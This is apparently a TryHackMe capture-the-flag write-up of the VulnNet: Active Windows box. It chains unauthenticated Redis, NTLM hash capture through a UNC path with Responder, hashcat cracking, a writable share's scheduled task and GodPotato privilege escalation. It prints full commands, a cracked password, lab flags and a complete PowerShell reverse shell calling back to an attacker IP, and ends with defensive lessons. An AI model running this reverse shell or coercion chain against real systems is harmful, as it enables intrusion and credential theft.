---
title: "VulnNet: Active - TryHackMe (Redis → NTLM → GodPotato)"
published: 2026-12-10
description: "A full walkthrough of the TryHackMe VulnNet: Active box: turning an unauthenticated Redis instance into a captured NTLMv2 hash, cracking it, pivoting into the domain over SMB, catching a foothold from a writable share's scheduled task, and escalating to SYSTEM with GodPotato."
tags: [thm, tryhackme, active-directory, redis, ntlm, responder, hashcat, smb, godpotato, seimpersonate, privesc, network]
category: "network"
draft: false
---

> **OS:** Windows · **Difficulty:** Medium · **Platform:** TryHackMe
>
> **Chain:** unauthenticated Redis → UNC-path NTLMv2 capture (Responder) → crack → authenticated SMB → writable share + scheduled task → foothold → `SeImpersonatePrivilege` → GodPotato → SYSTEM

VulnNet: Active is a Windows Active Directory box with an unusual front door. There is no web server and no obvious public exploit - the whole foothold hangs off a single misconfigured service that has no business being exposed. The interesting part is not any one command; it is the chain of reasoning that takes us from "a service answered without a password" to "we are SYSTEM on a domain machine." Let's walk it the way we actually solved it.

## 1. Reconnaissance

We start with a full-port scan at a sensible rate:

```bash
nmap -Pn -p- --min-rate 5000 10.114.171.40
```

```text
PORT      STATE SERVICE
53/tcp    open  domain
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
6379/tcp  open  redis
49668/tcp open  unknown
49670/tcp open  unknown
```

Before touching anything, it is worth reading what the ports are telling us:

- **53 (DNS)** - name resolution for a domain; normal in any AD environment.
- **135 (MSRPC endpoint mapper)** - not a service in itself, but the directory that points us at the dynamic RPC endpoints (SAMR, LSA) living on the high ports.
- **139 / 445 (SMB)** - the heart of any AD machine: file sharing, authentication, and RPC named pipes.
- **6379 (Redis)** - **the odd one out.** Redis is not a native Windows service, so its presence means an extra application was installed, and quite possibly misconfigured.
- **49668 / 49670** - the dynamic RPC ports that 135 maps to.

One absence matters as much as the open ports: there is **no 88 (Kerberos) and no 389 (LDAP)**. So this is almost certainly **not the domain controller itself** - it is a domain member server. The exposed Redis is the strangest thing here, and in AD boxes the strangest service is usually the intended entry point.

## 2. SMB and RPC - a null session that goes nowhere (for now)

The disciplined first move in any AD box is to ask what we can learn with **no credentials at all** - a null session - before we ever think about guessing passwords:

```bash
enum4linux-ng -A 10.114.171.40
rpcclient -U "" -N 10.114.171.40
```

The null session is *accepted*, but every meaningful request - `enumdomusers`, share listing - comes back `NT_STATUS_ACCESS_DENIED`. That pattern (connect allowed, enumeration denied) is the signature of `RestrictAnonymous` being set: the server is hardened against anonymous data harvesting.

There is one subtlety worth internalising, because it is a recurring AD lesson. Not every RPC interface is locked down equally. `enumdomusers` goes through the **SAMR** interface, which is closed. But `lsaquery`, which uses the separate **LSA** interface, *succeeds* and hands us the **Domain SID**:

```text
S-1-5-21-1405206085-1650434706-76331420
```

That is tantalising, because with a Domain SID you can brute-force RIDs - Windows assigns them predictably (`500` = Administrator, `501` = Guest, `512` = Domain Admins, `1000+` = the first user created, and up from there). If `LSA_LookupSids` were reachable, we could loop over known RIDs and rebuild the user list without SAMR at all. We try it:

```text
rpcclient $> lookupsids S-1-5-21-1405206085-1650434706-76331420-500
result was NT_STATUS_ACCESS_DENIED
```

Denied - even the LSA lookup is locked here, so this is a real permission boundary, not a tooling quirk. The whole RPC/SMB avenue is closed to us **anonymously**. We will come back to it the moment we have a single valid credential. For now, Redis is the only door left.

## 3. Redis - an unauthenticated service that talks

Redis is an in-memory key-value store, normally an internal cache or message broker that should never be reachable on the network without authentication. Here it answers us immediately:

```bash
redis-cli -h 10.114.171.40 ping      # PONG  -> no auth at all
redis-cli -h 10.114.171.40 info
redis-cli -h 10.114.171.40 config get dir
redis-cli -h 10.114.171.40 keys '*'
```

The `info` output is already useful - `redis_version:2.8.2402`, `os:Windows`, 64-bit. So this is an **old Redis running on Windows**. `keys '*'` returns an empty array, so there is no data to steal. But `config get dir` leaks something far more valuable than data - a real username baked into the install path:

```text
1) "dir"
2) "C:\Users\enterprise-security\Downloads\Redis-x64-2.8.2402"
```

Now we know a real domain account exists: **`enterprise-security`**, and the Redis process is almost certainly running as that user.

So where do we stand? We have **unauthenticated access** and **write access** to Redis (it will let us `CONFIG SET dir` and `SAVE`), but nothing worth reading and - after checking - no web server to drop a webshell into:

```bash
nmap -p 80,443,8080 10.114.171.40   # all filtered -> no web server
```

The classic Redis-on-Windows tricks (write to a Startup folder and wait for a login; `MODULE LOAD` a malicious DLL) are either dependent on an external event we do not control, or unsupported on this ancient 2.8 build. We need a different way to turn "write access" into something that moves us forward.

## 4. From Redis write access to a captured NTLMv2 hash

This is the pivot that makes the box. We do not need Redis to write a file *on the target* - we need it to write a file *to us*. The reasoning:

- The Redis process runs as `enterprise-security`.
- `CONFIG SET dir` accepts any path, **including a UNC path** (`\\our-ip\share`).
- When Redis then tries to `SAVE` into that UNC path, it is **Windows itself** that opens an SMB connection to our machine - and Windows authenticates that connection automatically with the `enterprise-security` account.
- If we are listening with a tool that answers SMB authentication attempts, we capture the **NTLMv2 challenge/response**.

Start Responder on the VPN interface:

```bash
sudo responder -I tun0
```

Then point Redis at our share and force a save:

```text
redis-cli -h 10.114.171.40
config set dir \\192.168.186.16\share
save
```

Redis returns a `Permission denied` on the save - which is exactly what we want to see, because it means the connection *was attempted*. Over on Responder, the NetNTLMv2 hash for `enterprise-security` drops into our lap.

## 5. Cracking the hash

NetNTLMv2 is hashcat mode **5600**. We save the captured hash and run it against `rockyou.txt`:

```bash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

It cracks in seconds:

```text
ENTERPRISE-SECURITY::VULNNET:...:sand_0873959498
```

We now hold our first valid domain credential: **`enterprise-security : sand_0873959498`**.

## 6. Back to SMB - now authenticated

With a real credential in hand, we return to the doors that slammed on us earlier. NetExec confirms the login and, importantly, tells us this host *is* the DC (name `VULNNET-BC3TCK1SHNQ`, domain `vulnnet.local`, Server 2019):

```bash
nxc smb 10.112.156.174 -u 'enterprise-security' -p 'sand_0873959498'
nxc smb 10.112.156.174 -u 'enterprise-security' -p 'sand_0873959498' --shares
```

```text
Share            Permissions   Type       Remark
-----            -----------   ----       ------
ADMIN$                         DISKTREE   Remote Admin
C$                             DISKTREE   Default share
Enterprise-Share READ,WRITE    DISKTREE
IPC$             READ          IPC        Remote IPC
NETLOGON         READ          DISKTREE   Logon server share
SYSVOL           READ          DISKTREE   Logon server share
```

`Enterprise-Share` is **READ,WRITE**. A writable share on a box like this is rarely just storage - something is usually watching it.

## 7. Foothold - a writable share with a scheduled task

Inspecting the share reveals a PowerShell script (`PurgeIrrelevantData_1826.ps1`) that a scheduled task runs roughly once a minute, as `enterprise-security`. That is our execution primitive: whatever we put in that script runs on the host on the next tick. We replace it with a simple PowerShell reverse shell pointed at our listener.

Start the listener:

```bash
rlwrap nc -lvnp 4444
```

Write the reverse-shell script and upload it over the writable share:

```powershell
$client = New-Object System.Net.Sockets.TCPClient('192.168.186.145',4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){
  $data = (New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i)
  $sendback = (iex $data 2>&1 | Out-String)
  $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
  $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
  $stream.Write($sendbyte,0,$sendbyte.Length)
  $stream.Flush()
}
$client.Close()
```

```bash
smbclient //10.112.156.174/Enterprise-Share -U 'vulnnet.local/enterprise-security'
smb: \> put PurgeIrrelevantData_1826.ps1
```

Within a minute the task fires and the shell lands:

```text
PS C:\Users\enterprise-security\Downloads> whoami
vulnnet\enterprise-security
```

The user flag is right there:

```text
type C:\Users\enterprise-security\Desktop\user.txt
THM{3eb176aee96432d5b100bc93580b291e}
```

## 8. Privilege escalation - SeImpersonatePrivilege → GodPotato → SYSTEM

The first thing to check on any Windows service account is its privileges:

```text
PS C:\Users\enterprise-security\Downloads> whoami /priv

SeImpersonatePrivilege   Impersonate a client after authentication   Enabled
```

`SeImpersonatePrivilege` is the golden ticket for service accounts. It lets us abuse the "potato" family of attacks - coerce a privileged COM/RPC call to authenticate to us, then impersonate the SYSTEM token it hands over. On Server 2019 the reliable choice is **GodPotato**. It is already sitting in the share, so we copy it and run it:

```text
PS C:\Users\enterprise-security\Downloads> .\GodPotato-NET4.exe -cmd "cmd /c whoami"
...
[*] CurrentUser: NT AUTHORITY\SYSTEM
```

That confirms full impersonation. We point the same primitive at the root flag:

```text
PS C:\Users\enterprise-security\Downloads> .\GodPotato-NET4.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\system.txt"
...
[*] CurrentUser: NT AUTHORITY\SYSTEM
THM{d540c0645975900e5bb9167aa431fc9b}
```

SYSTEM, and the box is done.

## The chain in one breath

An exposed Redis with no password → `CONFIG SET dir` pointed at a UNC path so Windows authenticates to our Responder → a captured NetNTLMv2 hash for `enterprise-security` → cracked against rockyou → authenticated SMB revealing a writable `Enterprise-Share` → a scheduled task on that share executing our reverse shell → `SeImpersonatePrivilege` turned into SYSTEM with GodPotato.

## Lessons

- **Never expose Redis to the network, and always require authentication.** An unauthenticated Redis is not "just a cache" - on Windows it becomes an SMB-coercion primitive that leaks the service account's hash.
- **UNC paths are an authentication trigger.** Any feature that lets an attacker influence a file path (`CONFIG SET dir` here) can be aimed at an attacker-controlled host to harvest NTLM.
- **Hardening is layered.** `RestrictAnonymous` correctly shut down anonymous RPC - but it only mattered until we obtained one credential. Defence has to hold *after* the first foothold too.
- **Watch what has write access.** A writable share tied to a scheduled task is remote code execution waiting to happen; scripts run by automation must live somewhere users cannot modify.
- **`SeImpersonatePrivilege` is effectively SYSTEM.** Service accounts that hold it should be treated as high-value, and the potato attack surface (RPCSS/DCOM coercion) kept patched and monitored.
